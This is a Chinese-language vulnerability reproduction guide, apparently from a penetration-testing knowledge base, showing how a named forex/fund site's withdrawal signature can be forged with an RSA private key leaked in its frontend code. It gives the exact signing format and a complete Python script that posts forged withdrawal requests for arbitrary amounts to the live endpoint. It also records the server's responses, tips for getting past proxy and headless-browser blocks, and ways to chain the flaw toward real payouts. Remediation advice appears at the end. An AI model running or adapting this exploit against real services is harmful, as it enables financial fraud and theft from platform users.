# open.wetradefx-cn.com 提现签名可离线伪造（服务端采信）——复现步骤

> 与同库 `frontend-chunk-hardcoded-rsa-private-key-withdraw-sign`（id 793）的区别：
> 793 是「前端泄露私钥 + 离线验活 + 判定方法」，其正文明确写着"服务端是否采信本轮未验证，只定 high"。
> 本条补的是**服务端运行时 A/B 实证**：用公开私钥重算的 sign 被接受、随机 sign 被拒、改金额后重算仍被接受。
> 与 id 794（/pay/front 审核族缺角色校验）是不同根因，勿混。

## 1. 适用面

- 资金/外汇/资金盘类 SPA：提现提交接口 body 带 `sign`，前端用 jsrsasign 本地 RSA 签名。
- 前端静态 chunk 匿名可下；私钥硬编码在字符串表里。
- 本文结论：**sign 承担完整性校验语义（覆盖金额 + 收款方），但其私钥公开于前端 → 校验形同虚设。**
  验证码/二次验证若仍独立生效，则只到"可伪造提现指令"，不构成"已出款"。

## 2. 前置条件

1. 一个普通客户登录会话：`Authorization: Bearer <token>`；
2. 该账号的 `deviceid` 与 `device_secret`（登录响应 / 前端 localStorage），用于每请求的
   `x-timestamp` / `x-nonce` / `x-signature` 头（拼接算法见同库
   `open-wetradefx-pay-front-withdrawal-audit-missing-role-check`，按目标当前 bundle 为准，不要硬编码旧拼接）；
3. 从匿名前端 chunk 还原的 RSA-2048 PKCS#1 私钥 PEM（方法与判据见 id 793）：
   `chunk-<id>.<hash>.js` 内 8 处 `SHA256withRSA`，业务签名模块内 `'\u003crandomKey\u003e': '-----BEGIN RSA PRIVATE KEY-----MIIEpQIB…'`；
4. 直连 `--noproxy '*'`，桌面 Chrome UA（走代理/无头 UA 容易 403 或拿到代理页，造成假阴性）。

## 3. 签名串形状（关键，错一个字符全部 1537）

前端两个调用点都是：

```js
signer(''.concat(login).concat(amount).concat(currency)
            .concat(userBankCardInfoId).concat(userRechargeAddressInfoId))
// 字面相接，无任何分隔符；空字段直接跳过

new KJUR.crypto.Signature({'alg':'SHA256withRSA'});
sig.init(PEM); sig.updateString(s); return hextob64(sig.sign());
```

即 `login=30035249, amount=1.00, currency=USD, card="", addr=""` → 待签串 `300352491.00USD`。
金额改 5000.00 → `300352495000.00USD`。

三个提现入口共用同一签名串：
`/pay/front/userWithdrawal`（type=1）、`/pay/front/userWithdrawal/createAgentWithdrawal`、
`/pay/front/userWithdrawal/createLdWithdrawal`。

## 4. 复现脚本

```python
#!/usr/bin/env python3
# 只做最小写：自有账号、自有收款方式、1.00 与 5000.00 各一发，不提交验证码
import base64, json, time, uuid, hmac, hashlib, sys
import requests
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import padding

BASE   = "https://open.wetradefx-cn.com"
PATH   = "/pay/front/userWithdrawal"
TOKEN  = "<REDACTED>"      # 客户会话 Bearer
DEVID  = "<REDACTED>"      # deviceid
DEVSEC = "<REDACTED>"      # device_secret
LOGIN  = "<login>"         # 数字账号
PEM    = "hardcoded_rsa_priv.pem"

def load_priv():
    p = serialization.load_pem_private_key(open(PEM, "rb").read(), password=None)
    assert p.key_size == 2048
    return p

def sign(priv, login, amount, currency, card="", addr=""):
    s = f"{login}{amount}{currency}{card}{addr}".encode()
    return base64.b64encode(priv.sign(s, padding.PKCS1v15(), hashes.SHA256())).decode()

def hmac_headers(method, path):
    """按目标前端当前算法生成，勿照抄旧示例；典型为 METHOD\nPATH\nTS\nNONCE\ndeviceid"""
    ts, nonce = str(int(time.time() * 1000)), uuid.uuid4().hex
    msg = "\n".join([method.upper(), path, ts, nonce, DEVID])
    sig = hmac.new(DEVSEC.encode(), msg.encode(), hashlib.sha256).hexdigest()
    return {"Authorization": f"Bearer {TOKEN}", "deviceid": DEVID,
            "x-timestamp": ts, "x-nonce": nonce, "x-signature": sig,
            "language": "en", "Content-Type": "application/json",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/130"}

def body(amount, sign_value):
    b = {"type": 1, "login": LOGIN, "amount": amount, "currency": "USD",
         "userBankCardInfoId": "", "userRechargeAddressInfoId": "",
         "verificationMode": 1, "verificationCode": ""}
    if sign_value is not None:
        b["sign"] = sign_value
    return b

def post(amount, sign_value, tag):
    r = requests.post(BASE + PATH, headers=hmac_headers("POST", PATH),
                      data=json.dumps(body(amount, sign_value)),
                      proxies={"http": None, "https": None}, timeout=20)
    print(tag, r.status_code, r.text[:400])
    return r

priv = load_priv()
ok1  = sign(priv, LOGIN, "1.00", "USD")
ok2  = sign(priv, LOGIN, "5000.00", "USD")
rand = base64.b64encode(b"\x00" * 256).decode()   # 与合法签名等长（344B）的随机串

post("1.00",    None, "[0] no-sign   ")
post("1.00",    rand, "[3] random    ")
post("1.00",    ok1,  "[1] valid     ")
post("5000.00", ok2,  "[2] amt=5000  ")
```

## 5. 判据（实测回显）

| 组 | 输入 | 回显 | 含义 |
|---|---|---|---|
| 0 | 不带 sign | `{"code":1537,"success":false,"message":"Signature verification failed."}` | 服务端强制校验 sign 字段 |
| 3 | 等长随机 base64 | 同上 1537 | 排除"只校验长度/base64" |
| 1 | 公开私钥签 `300352491.00USD` | `{"code":40009,"message":"The verification code is incorrect or has expired. Please request a new one."}` | **签名被接受**，越过验签落到验证码闸门 |
| 2 | 公开私钥签 `300352495000.00USD` | 同样 40009 | **任意金额重算签名仍被接受** → 完整性校验失效 |

辅助基线：空 body → `{"code":1502,"message":"Invalid payment parameters."}`（证明请求确实进了业务层，
1537/40009 都不是网关层伪响应）。

结论强度：
- 「签名完整性校验失效」= 实锤（A/B 单变量分叉 + 金额变量分叉）。
- 「能直接提走钱」= **未成立**：仍卡在 verificationCode；若目标验证码/2FA 另有缺陷可链，届时才升 critical。
  不要拿 40009 写成"提现成功"。

## 6. 常见失败原因

- 一律 1537：
  * 拼接串多了/少了分隔符或字段顺序不同（必须逐字符对齐前端 `concat` 顺序）；
  * 金额格式不同（`1.00` vs `1`，前端用字符串，不要按浮点数格式化）；
  * 私钥取自旧构建（chunk hash 变了就对不上，服务端可能已轮换公钥）；
  * `hextob64` 输出的是 base64，不是 hex —— 传 hex 必 1537。
- 一律 1502：缺 `type/login/amount/currency` 等必填项，或 JSON 未被正确发送（用 PowerShell `curl -d` 会破坏引号）。
- 403 / 边缘页：走了代理或无头 UA；改 `--noproxy '*'` + 桌面 UA。
- device 头过期/重放：`x-timestamp` 与本机时钟偏差过大，或 nonce 复用；每次请求重新生成。
- 拿到 40009 就宣称"任意提现"：越级。缺口是验证码，如实写 high。

## 7. 影响与后续

- sign 同时覆盖金额与收款方 → 攻击者可在**不接触服务端密钥**的情况下构造任意金额/任意收款卡的提现指令。
- 典型链路升级：验证码可枚举/可复用/可绕过（回复 40009 说明验签之后才校验验证码）→ 直接出款 = critical；
  或者审核端只信 body 中 amount/sign → 审核队列投毒。
- 修复：私钥立即轮换并从所有前端产物移除；改服务端持钥签名或直接以服务端存储的金额/收款方为准做二次校验。
- 取证：保存各组原始回显（code/message 全文），A/B 必须同 body 只差 sign，避免"看起来像"的误报。
